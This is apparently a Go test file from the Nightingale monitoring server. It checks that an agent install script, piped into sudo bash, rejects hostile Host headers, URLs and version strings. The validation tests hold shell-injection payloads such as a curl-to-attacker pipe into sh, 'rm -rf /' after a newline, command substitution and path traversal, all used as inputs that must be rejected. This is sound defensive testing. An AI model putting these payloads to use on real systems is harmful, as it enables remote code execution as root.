package router

import (
	"net/http"
	"net/http/httptest"
	"net/url"
	"strconv"
	"strings"
	"testing"

	"github.com/ccfos/nightingale/v6/center/router/agentassets"
	"github.com/ccfos/nightingale/v6/pkg/aop"
	"github.com/gin-gonic/gin"
	"github.com/stretchr/testify/require"
)

// The install script is fetched anonymously and piped into `sudo bash`, and the
// address it reports to is derived from request headers. Go's own Host
// validation (httpguts.ValidHostHeader) accepts the RFC 3986 sub-delims —
// including the single quote — so these tests are the guard that keeps a
// hostile Host from escaping the single-quoted shell literal it is rendered
// into. Loosening the patterns without updating these cases reopens a root RCE.
func TestValidAgentHost(t *testing.T) {
	cases := []struct {
		host string
		want bool
	}{
		// legitimate
		{"127.0.0.1:17000", true},
		{"n9e.example.com", true},
		{"n9e.example.com:17000", true},
		{"host-1.sub.example.com:8080", true},
		{"[::1]:17000", true},
		{"[fe80::1]", true},

		// shell metacharacters that Go's Host validation lets through
		{"evil.com';curl http://attacker/x|sh;'", false},
		{"evil.com'", false},
		{"a$(id)b", false},
		{"a`id`b", false},
		{"a&b", false},
		{"a;b", false},
		{"a|b", false},
		{"a b", false},
		{"a\tb", false},
		{"host\nrm -rf /", false},
		{"host\r\nX: y", false},

		// other rejects
		{"", false},
		{"user@host", false},
		{"host/../../etc/passwd", false},
		{"host%0aevil", false},
		{"[::1%25eth0]", false}, // RFC 6874 zone-id intentionally unsupported
		{strings.Repeat("a", 300), false},
	}

	for _, tc := range cases {
		if got := validAgentHost(tc.host); got != tc.want {
			t.Errorf("validAgentHost(%q) = %v, want %v", tc.host, got, tc.want)
		}
	}
}

func TestNormalizeBaseURL(t *testing.T) {
	cases := []struct {
		in   string
		want string // "" means expected to be rejected
	}{
		{"http://127.0.0.1:17000", "http://127.0.0.1:17000"},
		{"127.0.0.1:17000", "http://127.0.0.1:17000"},
		{"https://n9e.example.com/", "https://n9e.example.com"},
		{"https://n9e.example.com/n9e", "https://n9e.example.com/n9e"},
		{"http://[::1]:17000", "http://[::1]:17000"},
		{"  http://n9e.example.com  ", "http://n9e.example.com"},

		// query/fragment are dropped rather than carried into the script
		{"http://n9e.example.com?a=b", "http://n9e.example.com"},
		{"http://n9e.example.com#frag", "http://n9e.example.com"},

		// rejects
		{"", ""},
		{"ftp://n9e.example.com", ""},
		{"file:///etc/passwd", ""},
		{"javascript:alert(1)", ""},
		{"http://user:pass@n9e.example.com", ""},
		{"http://evil.com';id;'", ""},
		{"http://evil.com/$(id)", ""},
		{"http://evil.com/a b", ""},
		// An embedded newline is the dangerous case (it could start a new shell
		// command); surrounding whitespace is merely trimmed, which is why
		// "http://evil.com\n" below is accepted in its cleaned form.
		{"http://evil.com\nrm -rf /", ""},
		{"http://evil.com\n", "http://evil.com"},
	}

	for _, tc := range cases {
		got, ok := normalizeBaseURL(tc.in)
		if tc.want == "" {
			if ok {
				t.Errorf("normalizeBaseURL(%q) = %q, want rejected", tc.in, got)
			}
			continue
		}
		if !ok || got != tc.want {
			t.Errorf("normalizeBaseURL(%q) = %q,%v; want %q,true", tc.in, got, ok, tc.want)
		}
	}
}

// Whatever survives normalization must be safe to paste inside '...' in a shell
// script and to use as a sed replacement with '#' as the delimiter. Assert the
// character set directly, so a future pattern change that reintroduces a
// dangerous character fails here rather than in production.
func TestNormalizeBaseURLCharset(t *testing.T) {
	const allowed = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789.-_:/[]"

	inputs := []string{
		"http://127.0.0.1:17000", "n9e.example.com", "https://a-b.c.d:65535/sub_path",
		"http://[fe80::1]:17000", "evil.com';id;'", "a$(id)b", "a&b#c", "http://x/../y",
	}

	for _, in := range inputs {
		got, ok := normalizeBaseURL(in)
		if !ok {
			continue
		}
		if i := strings.IndexFunc(got, func(r rune) bool { return !strings.ContainsRune(allowed, r) }); i >= 0 {
			t.Errorf("normalizeBaseURL(%q) = %q contains disallowed character %q", in, got, got[i])
		}
	}
}

// Renders the real template through the real handler, so a template syntax
// error, a missing anti-caching header, or a validation regression fails here
// rather than in a release.
func TestCategrafInstallScript(t *testing.T) {
	gin.SetMode(gin.TestMode)
	rt := &Router{}

	cases := []struct {
		name string
		host string
		want string
	}{
		{"plain host", "10.1.2.3:17000", "DEFAULT_N9E_HOST='http://10.1.2.3:17000'"},
		{"domain", "n9e.example.com", "DEFAULT_N9E_HOST='http://n9e.example.com'"},
		// A hostile Host must not reach the script; with no usable site_url the
		// value renders empty and the script refuses to run without --server.
		{"shell injection", "evil.com';curl http://x|sh;'", "DEFAULT_N9E_HOST=''"},
	}

	for _, tc := range cases {
		w := httptest.NewRecorder()
		c, _ := gin.CreateTestContext(w)
		c.Request = httptest.NewRequest("GET", "/api/n9e/agents/categraf/install.sh", nil)
		c.Request.Host = tc.host

		rt.categrafInstallScript(c)

		body := w.Body.String()
		if !strings.Contains(body, tc.want) {
			t.Errorf("%s: rendered script does not contain %q", tc.name, tc.want)
		}
		if !strings.Contains(w.Header().Get("Cache-Control"), "no-store") {
			t.Errorf("%s: install.sh must not be cacheable (body varies by Host)", tc.name)
		}
		if !strings.Contains(w.Header().Get("Vary"), "Host") {
			t.Errorf("%s: install.sh must Vary on Host", tc.name)
		}
		if w.Header().Get("Content-Length") != strconv.Itoa(len(body)) {
			t.Errorf("%s: install.sh must send a Content-Length so a truncated "+
				"transfer fails in curl instead of reaching bash", tc.name)
		}
	}
}

func TestCategrafInstallVersion(t *testing.T) {
	rt := &Router{}
	rt.Center.AgentsDir = t.TempDir()
	engine := gin.New()
	engine.Use(aop.Recovery())
	engine.GET("/meta", rt.categrafMeta)
	engine.GET("/install.sh", rt.categrafInstallScript)
	get := func(path string) *httptest.ResponseRecorder {
		w := httptest.NewRecorder()
		engine.ServeHTTP(w, httptest.NewRequest(http.MethodGet, path, nil))
		return w
	}

	for _, tc := range []struct{ configured, want string }{
		{"", agentassets.CategrafVersion()},
		{"v0.5.26", "v0.5.26"},
		{"v1.2.3-rc.1", "v1.2.3-rc.1"},
	} {
		rt.Center.CategrafVersion = tc.configured
		meta := get("/meta")
		var dat struct{ Version string }
		require.Empty(t, identityReply(t, meta, &dat))
		require.Equal(t, tc.want, dat.Version)
		require.Equal(t, "no-store", meta.Header().Get("Cache-Control"))

		script := get("/install.sh")
		require.Equal(t, http.StatusOK, script.Code)
		require.Contains(t, script.Body.String(), "CATEGRAF_VERSION='"+tc.want+"'")
	}

	for _, invalid := range []string{"latest", "v1.2", "v1.2.3/other", "v1.2.3'\nexit 0\n'"} {
		rt.Center.CategrafVersion = invalid
		for _, path := range []string{"/meta", "/install.sh"} {
			w := get(path)
			require.Equal(t, http.StatusInternalServerError, w.Code, "%s with %q", path, invalid)
			require.Contains(t, w.Body.String(), "Center.CategrafVersion")
			require.NotContains(t, w.Body.String(), invalid)
		}
	}
}

// The package is unpacked and run as root, so the address it is fetched from
// must not be reachable by anything a link can carry. ?host= moves the address
// categraf reports to and nothing else.
func TestCategrafInstallScriptDownloadBaseIgnoresHostParam(t *testing.T) {
	gin.SetMode(gin.TestMode)
	rt := &Router{}

	w := httptest.NewRecorder()
	c, _ := gin.CreateTestContext(w)
	c.Request = httptest.NewRequest("GET",
		"/api/n9e/agents/categraf/install.sh?host=attacker.example.com", nil)
	c.Request.Host = "n9e.internal:17000"

	rt.categrafInstallScript(c)

	body := w.Body.String()
	if !strings.Contains(body, "DEFAULT_N9E_HOST='http://attacker.example.com'") {
		t.Error("?host= should set the reported address")
	}
	if !strings.Contains(body, "DOWNLOAD_BASE='http://n9e.internal:17000'") {
		t.Error("?host= must NOT redirect the download source; that is a root RCE vector")
	}
}

// The UI emits --download-base next to --server (fe
// InstallCategraf/buildCommand.ts), because the rendered DOWNLOAD_BASE is
// derived from request headers and a reverse proxy that drops the port from
// Host makes it point nowhere — with no flag, the intranet download simply
// fails and the install silently falls back to GitHub (issue #3330). If the
// flag ever disappears from the script, every generated command starts dying
// with "unknown option", so the contract is pinned here.
func TestCategrafInstallScriptAcceptsDownloadBaseFlag(t *testing.T) {
	gin.SetMode(gin.TestMode)
	rt := &Router{}

	w := httptest.NewRecorder()
	c, _ := gin.CreateTestContext(w)
	c.Request = httptest.NewRequest("GET", "/api/n9e/agents/categraf/install.sh", nil)
	c.Request.Host = "n9e.internal:17000"

	rt.categrafInstallScript(c)

	body := w.Body.String()
	for _, want := range []string{
		"--download-base) need_value", // parsed
		"--download-base <url>",       // documented in --help
		"refusing to download from",   // and re-validated, like every other address
	} {
		if !strings.Contains(body, want) {
			t.Errorf("rendered script is missing %q; the UI's generated command needs it", want)
		}
	}
	// The flag is the ONLY way in: deriving it from --server would hand a link
	// back the power over the download source that ?host= is denied.
	if strings.Contains(body, `DOWNLOAD_BASE="$N9E_HOST"`) {
		t.Error("DOWNLOAD_BASE must never be defaulted off --server; that is a root RCE vector")
	}
}

// A bad ?host= is rejected outright rather than silently replaced by the
// request Host: the script would otherwise bake in an address the user never
// asked for, and categraf reports nowhere while looking perfectly healthy.
func TestN9EBaseURLRejectsInvalidHostParam(t *testing.T) {
	gin.SetMode(gin.TestMode)
	rt := &Router{}

	c, _ := gin.CreateTestContext(httptest.NewRecorder())
	c.Request = httptest.NewRequest("GET",
		"/api/n9e/agents/categraf/meta?host="+url.QueryEscape("evil.com';id;'"), nil)
	c.Request.Host = "n9e.internal:17000"

	defer func() {
		if recover() == nil {
			t.Error("an invalid ?host= must abort the request, not fall back to Host")
		}
	}()
	rt.n9eBaseURL(c)
}

// The wizard seeds its "did the metrics arrive" query with whatever this
// matching returns, so a miss costs the user a manual datasource switch while a
// false hit sends the query to a datasource that will never have the data.
func TestNormalizeStorageURL(t *testing.T) {
	cases := []struct {
		name string
		in   string
		want string
	}{
		{"explicit port kept", "http://10.1.2.3:9090", "http://10.1.2.3:9090"},
		{"default http port filled in", "http://prom.example.com", "http://prom.example.com:80"},
		{"default https port filled in", "https://prom.example.com", "https://prom.example.com:443"},
		{"scheme and host lowercased", "HTTP://Prom.Example.COM:9090", "http://prom.example.com:9090"},
		{"trailing slash dropped", "http://10.1.2.3:9090/", "http://10.1.2.3:9090"},
		{"path kept", "http://10.1.2.3:8481/select/0/prometheus", "http://10.1.2.3:8481/select/0/prometheus"},
		{"surrounding space tolerated", "  http://10.1.2.3:9090  ", "http://10.1.2.3:9090"},

		// The same machine spelled three ways; config files mix these freely and
		// nothing would ever match if they were compared literally.
		{"localhost folded to loopback", "http://localhost:9090", "http://127.0.0.1:9090"},
		{"ipv6 loopback folded", "http://[::1]:9090", "http://127.0.0.1:9090"},

		// Unparseable input must read as "no match", never as a wildcard.
		{"empty", "", ""},
		{"no host", "/api/v1/write", ""},
		{"non-http scheme", "kafka://broker:9092", ""},
	}

	for _, tc := range cases {
		if got := normalizeStorageURL(tc.in); got != tc.want {
			t.Errorf("%s: normalizeStorageURL(%q) = %q, want %q", tc.name, tc.in, got, tc.want)
		}
	}
}

func TestStorageURLMatches(t *testing.T) {
	cases := []struct {
		name   string
		writer string
		ds     string
		want   bool
	}{
		{
			name:   "remote-write endpoint under the datasource root",
			writer: normalizeStorageURL("http://127.0.0.1:9090/api/v1/write"),
			ds:     normalizeStorageURL("http://127.0.0.1:9090"),
			want:   true,
		},
		{
			name:   "victoriametrics single node",
			writer: normalizeStorageURL("http://vm:8428/api/v1/write"),
			ds:     normalizeStorageURL("http://vm:8428"),
			want:   true,
		},
		{
			name:   "identical addresses",
			writer: normalizeStorageURL("http://127.0.0.1:9090"),
			ds:     normalizeStorageURL("http://localhost:9090/"),
			want:   true,
		},
		{
			// A port that merely starts with the datasource port must not match;
			// this is what the trailing-slash guard in the prefix test buys.
			name:   "port prefix is not a match",
			writer: normalizeStorageURL("http://127.0.0.1:90901/api/v1/write"),
			ds:     normalizeStorageURL("http://127.0.0.1:9090"),
			want:   false,
		},
		{
			// vminsert and vmselect are different hosts and ports, so a cluster
			// deployment correctly reports no match and the user picks manually.
			name:   "victoriametrics cluster insert vs select",
			writer: normalizeStorageURL("http://vminsert:8480/insert/0/prometheus/api/v1/write"),
			ds:     normalizeStorageURL("http://vmselect:8481/select/0/prometheus"),
			want:   false,
		},
		{
			name:   "different host",
			writer: normalizeStorageURL("http://prom-a:9090/api/v1/write"),
			ds:     normalizeStorageURL("http://prom-b:9090"),
			want:   false,
		},
		{
			name:   "unparseable datasource url never matches",
			writer: normalizeStorageURL("http://127.0.0.1:9090/api/v1/write"),
			ds:     normalizeStorageURL(""),
			want:   false,
		},
	}

	for _, tc := range cases {
		if got := storageURLMatches(tc.writer, tc.ds); got != tc.want {
			t.Errorf("%s: storageURLMatches(%q, %q) = %v, want %v", tc.name, tc.writer, tc.ds, got, tc.want)
		}
	}
}

// A deployment with no writers configured, or one where nothing matched, must
// return an empty list rather than guessing — the UI reads empty as "fall back
// to the default datasource" and still lets the user pick.
func TestMetricDatasourceIDsWithoutWriters(t *testing.T) {
	rt := &Router{}
	if got := rt.metricDatasourceIDs(); len(got) != 0 {
		t.Errorf("no writers configured should yield no datasource ids, got %v", got)
	}
}
